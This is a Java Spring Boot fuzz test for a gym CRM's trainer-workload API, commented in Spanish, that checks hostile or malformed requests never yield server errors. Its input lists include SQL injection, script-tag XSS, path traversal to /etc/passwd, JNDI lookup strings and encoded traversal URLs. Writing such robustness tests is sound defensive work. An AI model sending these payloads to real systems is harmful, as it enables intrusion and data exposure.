package com.gymcrm.workload;

import com.gymcrm.workload.security.ServiceJwtProperties;
import com.gymcrm.workload.support.TestTokens;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.http.HttpMethod;
import org.springframework.http.MediaType;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.request.MockHttpServletRequestBuilder;
import org.springframework.test.web.servlet.request.MockMvcRequestBuilders;

import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

import static org.assertj.core.api.Assertions.assertThat;

/**
 * Bombardea la API con entradas hostiles y exige que NINGUNA devuelva un 5xx (ni lance una excepcion sin
 * manejar, que en un servidor real seria un 500). El criterio del enunciado es que un error como un
 * NullPointerException nunca le llegue al usuario como "Internal Server Error": cada entrada mala tiene que
 * terminar en el 4xx que corresponde (400, 401, 403, 404, 405, 415...), con un mensaje claro.
 *
 * <p>Combina cada campo del contrato con una lista de valores malignos (nulos, tipos incorrectos, desbordes,
 * fechas imposibles, inyecciones, cadenas gigantes), mas JSON roto, rutas raras, metodos no soportados, tipos de
 * contenido incorrectos y cabeceras de autenticacion mal formadas.</p>
 */
@SpringBootTest
@AutoConfigureMockMvc
class NoServerErrorsFuzzTest {

    private static final Map<String, String> VALID_FIELDS = new LinkedHashMap<>();

    static {
        VALID_FIELDS.put("trainerUsername", "\"Fuzz.Trainer\"");
        VALID_FIELDS.put("trainerFirstName", "\"Fuzz\"");
        VALID_FIELDS.put("trainerLastName", "\"Trainer\"");
        VALID_FIELDS.put("isActive", "true");
        VALID_FIELDS.put("trainingDate", "\"2026-10-16\"");
        VALID_FIELDS.put("trainingDuration", "60");
        VALID_FIELDS.put("actionType", "\"ADD\"");
    }

    /** Valores JSON "crudos" (ya con sus comillas si son texto) que ningun campo deberia hacer reventar. */
    private static final List<String> HOSTILE_VALUES = List.of(
            "null", "\"\"", "\"   \"", "0", "-1", "1", "2147483647", "2147483648", "9223372036854775808",
            "1.5", "1e999", "-0", "true", "false", "[]", "{}", "[1,2,3]", "{\"a\":1}",
            "\"" + "x".repeat(100_000) + "\"", "\"\\u0000\"", "\"💥\"", "\"' OR 1=1 --\"",
            "\"<script>alert(1)</script>\"", "\"../../etc/passwd\"", "\"2026-02-30\"", "\"0000-00-00\"",
            "\"+999999999-12-31\"", "\"-999999999-01-01\"", "\"10/16/2026\"", "20261016", "[2026,10,16]",
            "\"add\"", "\"ADD \"", "\"60\"", "\"%s%s%s\"", "\"${jndi:ldap://x/a}\"", "\"NaN\"", "\"\\n\\r\"");

    private static final List<String> BROKEN_BODIES = List.of(
            "", " ", "null", "[]", "[{}]", "{}", "123", "\"text\"", "true", "{", "}", "{\"a\":", "\u0000",
            "{\"trainerUsername\":\"a\",\"trainerUsername\":\"b\"}", "[".repeat(5000), "{\"a\":".repeat(2000),
            "{\"trainerUsername\":\"" + "é".repeat(300_000) + "\"}", "<xml/>", "trainerUsername=a&actionType=ADD");

    @Autowired
    private MockMvc mockMvc;
    @Autowired
    private ServiceJwtProperties properties;

    private TestTokens tokens;

    @BeforeEach
    void setUp() {
        tokens = TestTokens.from(properties);
    }

    /** Ejecuta el request y anota cualquier 5xx o excepcion sin manejar; devuelve el status (o -1 si exploto). */
    private int statusOf(MockHttpServletRequestBuilder request, String label, List<String> serverErrors) {
        try {
            int status = mockMvc.perform(request).andReturn().getResponse().getStatus();
            if (status >= 500) {
                serverErrors.add(status + " <- " + label);
            }
            return status;
        } catch (Throwable error) {
            serverErrors.add("EXCEPCION " + error.getClass().getSimpleName() + " <- " + label);
            return -1;
        }
    }

    private static String bodyWith(String field, String rawValue) {
        StringBuilder json = new StringBuilder("{");
        VALID_FIELDS.forEach((name, value) -> {
            if (json.length() > 1) {
                json.append(',');
            }
            json.append('"').append(name).append("\":").append(name.equals(field) ? rawValue : value);
        });
        return json.append('}').toString();
    }

    private static String abbreviated(String text) {
        return text.length() > 60 ? text.substring(0, 60) + "...(" + text.length() + " chars)" : text;
    }

    @Test
    @DisplayName("cada campo del aviso, con cada valor hostil: nunca un 5xx")
    void camposHostiles_nuncaDan5xx() {
        List<String> serverErrors = new ArrayList<>();
        int requests = 0;
        for (String field : VALID_FIELDS.keySet()) {
            for (String hostile : HOSTILE_VALUES) {
                statusOf(MockMvcRequestBuilders.post("/api/trainer-workloads").with(tokens.asWriter())
                                .contentType(MediaType.APPLICATION_JSON).content(bodyWith(field, hostile)),
                        field + " = " + abbreviated(hostile), serverErrors);
                requests++;
            }
        }

        assertThat(requests).isGreaterThan(250);
        assertThat(serverErrors).as("respuestas 5xx").isEmpty();
    }

    @Test
    @DisplayName("cuerpos rotos, vacios o de otro formato: nunca un 5xx")
    void cuerposRotos_nuncaDan5xx() {
        List<String> serverErrors = new ArrayList<>();
        for (String body : BROKEN_BODIES) {
            int status = statusOf(MockMvcRequestBuilders.post("/api/trainer-workloads").with(tokens.asWriter())
                    .contentType(MediaType.APPLICATION_JSON).content(body), "cuerpo " + abbreviated(body), serverErrors);
            assertThat(status).as("cuerpo " + abbreviated(body)).isBetween(400, 499);
        }

        assertThat(serverErrors).isEmpty();
    }

    @Test
    @DisplayName("tipos de contenido incorrectos o ausentes: 4xx, nunca 5xx")
    void tiposDeContenido_nuncaDan5xx() {
        List<String> serverErrors = new ArrayList<>();
        String valid = bodyWith("none", "0");
        for (String contentType : new String[]{"text/plain", "application/xml", "multipart/form-data",
                "application/x-www-form-urlencoded", "application/json;charset=UTF-16", "application/*",
                "application/json;;;", "invalido", ""}) {
            MockHttpServletRequestBuilder request = MockMvcRequestBuilders.post("/api/trainer-workloads")
                    .with(tokens.asWriter()).content(valid);
            if (!contentType.isEmpty()) {
                request.header("Content-Type", contentType);
            }
            statusOf(request, "Content-Type: " + contentType, serverErrors);
        }
        statusOf(MockMvcRequestBuilders.post("/api/trainer-workloads").with(tokens.asWriter()), "sin cuerpo ni Content-Type",
                serverErrors);

        assertThat(serverErrors).isEmpty();
    }

    @Test
    @DisplayName("usernames, anios y meses raros en la URL: nunca un 5xx")
    void rutasRaras_nuncaDan5xx() {
        List<String> serverErrors = new ArrayList<>();
        List<String> usernames = List.of("%00", "..", "a b", "x".repeat(5000), "💥", ";jsessionid=1", "' OR 1=1",
                "<script>", "null", "John.Doe");
        List<String> numbers = List.of("0", "13", "-1", "abc", "1e1", "٣", "99999999999", "+5", " ", "01", "2026.5", "%");

        for (String username : usernames) {
            statusOf(MockMvcRequestBuilders.get("/api/trainer-workloads/{u}", username).with(tokens.asReader()),
                    "GET username=" + abbreviated(username), serverErrors);
            for (String number : numbers) {
                statusOf(MockMvcRequestBuilders.get("/api/trainer-workloads/{u}/years/{y}/months/{m}", username, "2026", number)
                                .with(tokens.asReader()),
                        "GET " + abbreviated(username) + " mes=" + number, serverErrors);
                statusOf(MockMvcRequestBuilders.get("/api/trainer-workloads/{u}/years/{y}/months/{m}", username, number, "10")
                                .with(tokens.asReader()),
                        "GET " + abbreviated(username) + " anio=" + number, serverErrors);
            }
        }

        assertThat(serverErrors).isEmpty();
    }

    @Test
    @DisplayName("todos los metodos HTTP sobre todas las rutas: nunca un 5xx")
    void metodosNoSoportados_nuncaDan5xx() {
        List<String> serverErrors = new ArrayList<>();
        for (String path : List.of("/api/trainer-workloads", "/api/trainer-workloads/John.Doe",
                "/api/trainer-workloads/John.Doe/years/2026/months/10", "/api/trainer-workloads/", "/api", "/")) {
            for (HttpMethod method : List.of(HttpMethod.GET, HttpMethod.POST, HttpMethod.PUT, HttpMethod.PATCH,
                    HttpMethod.DELETE, HttpMethod.HEAD, HttpMethod.OPTIONS, HttpMethod.TRACE)) {
                statusOf(MockMvcRequestBuilders.request(method, path)
                                .with(TestTokens.bearer(tokens.valid("workload:read workload:write"))),
                        method + " " + path, serverErrors);
            }
        }

        assertThat(serverErrors).isEmpty();
    }

    @Test
    @DisplayName("cabeceras Accept raras, tambien en las respuestas de ERROR: nunca un 5xx")
    void cabeceraAccept_nuncaDa5xx() {
        List<String> serverErrors = new ArrayList<>();
        for (String accept : new String[]{"application/xml", "text/html", "image/png", "*/*;q=abc", "application/json;q=",
                "invalid", "", "text/*", "application/problem+xml", "a/b;c=d;e", "x".repeat(20_000), "application/json,,,"}) {
            String label = "Accept: " + abbreviated(accept);
            statusOf(MockMvcRequestBuilders.get("/api/trainer-workloads/Nadie.Existe").with(tokens.asReader())
                    .header("Accept", accept), "GET 404 | " + label, serverErrors);
            statusOf(MockMvcRequestBuilders.post("/api/trainer-workloads").with(tokens.asWriter())
                    .contentType(MediaType.APPLICATION_JSON).content("{}").header("Accept", accept),
                    "POST 400 | " + label, serverErrors);
            statusOf(MockMvcRequestBuilders.get("/api/trainer-workloads/John.Doe").header("Accept", accept),
                    "GET 401 | " + label, serverErrors);
            statusOf(MockMvcRequestBuilders.get("/api/trainer-workloads/John.Doe")
                    .with(TestTokens.bearer(tokens.valid("workload:write"))).header("Accept", accept),
                    "GET 403 | " + label, serverErrors);
        }

        assertThat(serverErrors).isEmpty();
    }

    @Test
    @DisplayName("URLs deformes (traversal, barras dobles, caracteres codificados, enormes) y parametros repetidos: nunca un 5xx")
    void urlsDeformes_nuncaDan5xx() {
        List<String> serverErrors = new ArrayList<>();
        for (String url : new String[]{"//api//trainer-workloads", "/api/trainer-workloads/..;/x",
                "/api/%2e%2e/trainer-workloads", "/api/trainer-workloads/%2F", "/api/trainer-workloads/%5C",
                "/api/trainer-workloads/%00", "/api/trainer-workloads/%25", "/api/./trainer-workloads",
                "/api/" + "a/".repeat(3000), "/api/trainer-workloads?" + "a=1&".repeat(3000),
                "/api/trainer-workloads/John.Doe/years/2026/months/10?x=1&x=2", "/api/trainer-workloads/John.Doe?=&&=x&%=%",
                "/swagger-ui/../api/trainer-workloads", "/v3/api-docs/..%2f..%2fapi", "/actuator/../api/trainer-workloads"}) {
            try {
                int status = mockMvc.perform(MockMvcRequestBuilders.get(new java.net.URI(url))
                        .with(tokens.asReader())).andReturn().getResponse().getStatus();
                if (status >= 500) {
                    serverErrors.add(status + " <- " + abbreviated(url));
                }
            } catch (java.net.URISyntaxException notAValidUri) {
                // No hay request que armar: el cliente real tampoco podria mandar esa URL.
            } catch (Throwable error) {
                serverErrors.add("EXCEPCION " + error.getClass().getSimpleName() + " <- " + abbreviated(url));
            }
        }

        assertThat(serverErrors).isEmpty();
    }

    @Test
    @DisplayName("cabeceras Authorization y X-Transaction-Id mal formadas: 401, nunca 5xx")
    void cabecerasMalFormadas_nuncaDan5xx() {
        List<String> serverErrors = new ArrayList<>();
        for (String authorization : new String[]{"Bearer", "Bearer ", "Bearer a b c", "bearer token", "Basic eHl6",
                "Bearer " + "a".repeat(20_000), "Bearer áéí💥", "Bearer a.b.c", "Bearer ..", "Digest x", "NTLM x"}) {
            int status = statusOf(MockMvcRequestBuilders.get("/api/trainer-workloads/John.Doe")
                            .header("Authorization", authorization), "Authorization: " + abbreviated(authorization),
                    serverErrors);
            assertThat(status).as("Authorization: " + abbreviated(authorization)).isEqualTo(401);
        }
        for (String transactionId : new String[]{"", " ", "a", "x".repeat(10_000), "💥💥💥💥💥💥💥💥", "a\nb\nc\nd\ne\nf\ng\nh",
                "../../", "${jndi:ldap://x}"}) {
            statusOf(MockMvcRequestBuilders.get("/api/trainer-workloads/John.Doe").with(tokens.asReader())
                    .header("X-Transaction-Id", transactionId), "GET X-Transaction-Id: " + abbreviated(transactionId),
                    serverErrors);
            // Con POST + cuerpo, Spring MVC LEE las cabeceras al armar el argumento: ahi el firewall de Spring
            // Security puede rechazar un valor con saltos de linea. Tiene que ser un 400, no un 500.
            statusOf(MockMvcRequestBuilders.post("/api/trainer-workloads").with(tokens.asWriter())
                            .contentType(MediaType.APPLICATION_JSON).content(bodyWith("none", "0"))
                            .header("X-Transaction-Id", transactionId),
                    "POST X-Transaction-Id: " + abbreviated(transactionId), serverErrors);
        }

        assertThat(serverErrors).isEmpty();
    }
}
